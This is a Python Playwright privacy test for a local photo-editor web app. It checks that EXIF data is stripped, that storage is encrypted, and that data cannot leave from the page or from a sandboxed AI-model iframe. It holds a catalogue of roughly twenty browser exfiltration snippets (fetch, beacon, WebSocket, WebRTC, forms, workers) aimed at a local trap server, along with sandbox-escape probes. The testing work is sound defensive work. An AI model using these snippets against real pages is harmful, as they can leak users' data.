"""Stops a version from being published if it does not keep what it promises.

    npm run build && npx vite preview --port 4175 &
    python3 scripts/privacy.py

Opens the page as it is published, edits a photo that carries a place and a phone model, and checks that
nothing asks for anything outside, that what is kept cannot be read, that an attempt to leave is stopped, that
the photo comes out clean and that all of it also works with no connection.
"""
import base64
import io
import re
import socket
import tempfile
import threading
import urllib.request
from pathlib import Path

from PIL import Image
from playwright.sync_api import Error, expect, sync_playwright

PAGE = 'http://localhost:4175/'
PHONE = 'iPhone 15 Pro Max'
CLIP = str(Path(__file__).parent / 'media/pelota.mp4')

# All the ways that there are in a worker
FRESH = '''for (const go of [(s) => fetch(s).catch(() => {}), (s) => { const o = new XMLHttpRequest(); o.open('GET', s); o.send() }, (s) => new WebSocket(s.replace('http', 'ws')), (s) => new EventSource(s), (s) => importScripts(s), (s) => import(s).catch(() => {}), (s) => new WebTransport(s.replace('http', 'https'))]) try { go(OUT) } catch {}'''
# Every way a page has of sending something, tried from inside the page itself
OUT = 'http://127.0.0.1:4999/'
ESCAPES = {
    'fetch': "fetch(OUT, { mode: 'no-cors' }).catch(() => {})",
    'xhr': "const o = new XMLHttpRequest(); o.open('GET', OUT); o.send()",
    'image': 'new Image().src = OUT',
    'script': "const o = document.createElement('script'); o.src = OUT; document.head.append(o)",
    'frame': "const o = document.createElement('iframe'); o.src = OUT; document.body.append(o)",
    'socket': "new WebSocket(OUT.replace('http', 'ws'))",
    'beacon': "navigator.sendBeacon(OUT, 'foto')",
    'form': "const o = Object.assign(document.createElement('form'), { action: OUT, method: 'post' }); document.body.append(o); o.submit()",
    'style': "document.body.style.backgroundImage = `url(${OUT})`",
    'font': "new FontFace('x', `url(${OUT})`).load().catch(() => {})",
    'prefetch': "const o = document.createElement('link'); o.rel = 'prefetch'; o.href = OUT; document.head.append(o)",
    'events': 'new EventSource(OUT)',
    'video': "const o = document.createElement('video'); o.src = OUT; o.load()",
    'worker': 'new Worker(OUT)',
    # Newly made, a worker has again all that has been taken away from the page: here only the policy stops it
    'inside a worker': "new Worker(URL.createObjectURL(new Blob([FRESH.replace('OUT', JSON.stringify(OUT))])))",
    # It goes by a way of its own, which the security policy does not see
    'call': "const o = new RTCPeerConnection({ iceServers: [{ urls: 'stun:127.0.0.1:4998' }] }); o.createDataChannel('foto'); o.createOffer().then((oOffer) => o.setLocalDescription(oOffer))",
    'transport': "new WebTransport(OUT.replace('http', 'https'))",
    'popup': 'window.open(OUT)',
    'navigation': 'location.href = OUT',
}

# The room of the artificial intelligence has less than a page: not even the site of the app, nor what it keeps
OWN = {
    'the site of the app': "new Promise((fnDone) => { const o = new Worker(URL.createObjectURL(new Blob(['fetch(\"http://localhost:4175/fuentes.txt\").then(() => postMessage(\"open\"), () => postMessage(\"stopped\"))']))); o.onmessage = ({ data }) => fnDone(data) })",
    'the projects': "new Promise((fnDone) => { const o = indexedDB.open('offrame'); o.onsuccess = () => fnDone('open'); o.onerror = () => fnDone('stopped') })",
    'the notes': "localStorage.length",
    'the models that are kept': "caches.keys()",
    'the page that opened it': "parent.document.title",
    'the address of the app': "parent.location.href",
}
# The same room, with something added to its code
CHANGED = """async () => {
  const oOther = document.createElement('iframe')
  oOther.sandbox.add('allow-scripts')
  oOther.srcdoc = document.querySelector('iframe').srcdoc.replace('<script>', "<script>parent.postMessage({ fell: 'open' }, '*');")
  const oSaid = new Promise((fnDone) => addEventListener('message', ({ source, data }) => source === oOther.contentWindow && fnDone(data.fell)))
  document.body.append(oOther)
  const sSaid = await Promise.race([oSaid, new Promise((fnDone) => setTimeout(() => fnDone('stopped'), 1500))])
  oOther.remove()
  return sSaid
}"""
# And where the model itself runs there is not even a page
INSIDE = ['fetch', 'XMLHttpRequest', 'WebSocket', 'EventSource', 'WebTransport', 'RTCPeerConnection', 'importScripts', 'indexedDB', 'caches', 'BroadcastChannel', 'Worker']


class Trap:
    """A site that is not ours. It writes down whatever reaches it.

    Chrome may open an empty connection before it applies the policy; what counts is that nothing is said through it.
    """

    def __init__(self):
        self.aHeard = []
        self.oSocket = socket.create_server(('127.0.0.1', 4999))
        threading.Thread(target=self.wait, daemon=True).start()
        # Calls do not knock at the door: they throw letters
        self.oLetters = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        self.oLetters.bind(('127.0.0.1', 4998))
        threading.Thread(target=self.read, daemon=True).start()

    def read(self):
        while True:
            self.aHeard.append(f'letter of {len(self.oLetters.recv(2048))} bytes')

    def wait(self):
        while True:
            threading.Thread(target=self.listen, args=(self.oSocket.accept()[0],), daemon=True).start()

    def listen(self, oCaller):
        oCaller.settimeout(5)
        try:
            if aSaid := oCaller.recv(400):
                self.aHeard.append(aSaid.split(b'\r\n')[0].decode(errors='replace'))
            oCaller.sendall(b'HTTP/1.1 200 OK\r\nAccess-Control-Allow-Origin: *\r\nContent-Length: 2\r\nConnection: close\r\n\r\nok')
        except OSError:
            pass
        oCaller.close()


def make_photo() -> str:
    oExif = Image.Exif()
    oExif[0x0110] = PHONE
    oExif[0x8825] = {1: 'N', 2: (40.0, 29.0, 0.0), 3: 'W', 4: (3.0, 42.0, 0.0)}
    sPath = Path(tempfile.mkdtemp()) / 'foto.jpg'
    Image.linear_gradient('L').resize((1600, 1200)).convert('RGB').save(sPath, exif=oExif)
    assert PHONE.encode() in sPath.read_bytes()
    return str(sPath)


def edit_photo(oPage, sPhoto: str) -> bytes:
    oPage.get_by_label('Foto: abrir una foto').set_input_files(sPhoto)
    oPage.get_by_role('slider', name='Exposición').fill('30')
    oPage.get_by_role('button', name='Exportar').click()
    oSave = oPage.get_by_role('button', name='Guardar JPG')
    expect(oSave).to_be_enabled(timeout=120_000)
    with oPage.expect_download() as oWait:
        oSave.click()
    oPage.get_by_role('button', name='Guardar y volver al menú').click()
    return Path(oWait.value.path()).read_bytes()


def try_escapes(oWhere, oPage, oTrap):
    """From a page or from what there is inside it."""
    for sName, sTry in ESCAPES.items():
        try:
            oWhere.evaluate(f"([OUT, FRESH]) => {{ try {{ {sTry} }} catch {{}} }}", [OUT + sName, FRESH])
        except Error:
            # It has lost itself trying to get out
            assert sName == 'navigation', sName
        oPage.wait_for_timeout(1500 if sName == 'call' else 400)
        assert not oTrap.aHeard, (sName, oTrap.aHeard)
        assert oPage.url == PAGE and len(oPage.context.pages) == 1, (sName, oPage.url)


def open_room(oPage):
    """The room is open while something is being chosen in a video."""
    oPage.get_by_role('button', name='Privacidad y ajustes').first.click()
    oPage.get_by_role('button', name='Abrir las pruebas').click()
    oPage.get_by_role('button', name='Descargar los modelos').click()
    expect(oPage.get_by_text('Ya están en este dispositivo')).to_be_visible(timeout=300_000)
    oPage.get_by_label('Vídeo con alguien').set_input_files(CLIP)
    oPage.get_by_role('button', name='Elegir qué seguir').click()
    expect(oPage.get_by_text('Toca lo que quieras seguir')).to_be_visible(timeout=120_000)
    [oRoom] = [oFrame for oFrame in oPage.frames if oFrame != oPage.main_frame]
    return oRoom, oPage.workers[-1]


# Everything that is kept in the device, as it is kept
KEPT = """async () => {
  const oBase = await new Promise((fnDone) => { const o = indexedDB.open('offrame'); o.onsuccess = () => fnDone(o.result) })
  let sAll = ''
  for (const s of ['cards', 'projects', 'pictures']) {
    const aKept = await new Promise((fnDone) => { const o = oBase.transaction(s).objectStore(s).getAll(); o.onsuccess = () => fnDone(o.result) })
    for (const o of aKept) sAll += s + new TextDecoder('latin1').decode(o.data)
  }
  const oKey = await new Promise((fnDone) => { const o = oBase.transaction('keys').objectStore('keys').get('main'); o.onsuccess = () => fnDone(o.result) })
  const bKeyOut = await crypto.subtle.exportKey('raw', oKey.key).then(() => true, () => false)
  oBase.close()
  return { all: sAll + JSON.stringify({ ...localStorage }), keyOut: bKeyOut }
}"""


with sync_playwright() as p:
    oBrowser = p.chromium.launch(executable_path='/usr/bin/google-chrome', args=['--no-sandbox', '--enable-unsafe-swiftshader'])
    oContext = oBrowser.new_context()
    # Everything that the page asks for, whether it gets an answer or not
    aLeft = []
    oContext.on('request', lambda oRequest: aLeft.append(oRequest.url))
    outside = lambda: [sUrl for sUrl in aLeft if not sUrl.startswith((PAGE, 'blob:', 'data:'))]
    oPage = oContext.new_page()
    oPage.goto(PAGE)
    sPhoto = make_photo()

    aOut = edit_photo(oPage, sPhoto)
    oExif = Image.open(io.BytesIO(aOut)).getexif()
    assert not oExif.get_ifd(0x8825) and 0x0110 not in oExif and PHONE.encode() not in aOut, 'The photo still says where or with what it was taken'
    assert not outside(), outside()
    print('Edits and exports without asking for anything outside, and the photo comes out clean')

    mKept = oPage.evaluate(KEPT)
    assert all(s in mKept['all'] for s in ('cards', 'projects', 'pictures')), 'Nothing was kept'
    assert not mKept['keyOut'], 'The key can be taken out'
    for sClue in (PHONE, 'JFIF', 'Exif', 'data:image', 'foto', 'layers', 'exposure'):
        assert sClue not in mKept['all'], f'What is kept can be read: {sClue}'
    print('What is kept in the device cannot be read')

    oTrap = Trap()
    urllib.request.urlopen(OUT + 'hola').read()
    oLetter = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    oLetter.sendto(b'hola', ('127.0.0.1', 4998))
    oPage.wait_for_timeout(300)
    assert len(oTrap.aHeard) == 2, 'The trap itself does not hear everything'
    oTrap.aHeard.clear()
    try_escapes(oPage, oPage, oTrap)
    print('Stopped in the page:', ', '.join(ESCAPES))

    oPage.reload()
    oRoom, oMind = open_room(oPage)
    assert oMind.url.startswith('blob:null/') and oRoom.evaluate('origin') == 'null', 'The room has an address'
    for sName, sTry in OWN.items():
        sSaid = oRoom.evaluate(f"async () => {{ try {{ return String(await ({sTry})) }} catch (oError) {{ return oError === 0 ? 'open' : 'stopped' }} }}")
        assert sSaid == 'stopped', (sName, sSaid)
    print('Out of reach of the room:', ', '.join(OWN))
    THERE = '(aNames) => aNames.filter((sName) => self[sName] !== undefined)'
    assert not (aThere := oMind.evaluate(THERE, INSIDE)), aThere
    assert (aThere := oRoom.evaluate(THERE, INSIDE)) == ['Worker'], aThere
    print('Not even there where the model runs:', ', '.join(INSIDE))
    assert oPage.evaluate(CHANGED) == 'stopped', 'The room runs code that is not its own'
    print('With a single letter changed, the code of the room does not run')
    try_escapes(oRoom, oPage, oTrap)
    print('Stopped in the room too')
    oPage.reload()

    oPage.evaluate('navigator.serviceWorker.ready')
    oPage.wait_for_timeout(1500)
    oContext.set_offline(True)
    oPage.reload()
    assert edit_photo(oPage, sPhoto)
    print('Edits and exports with no connection')
    oBrowser.close()
print('OK')
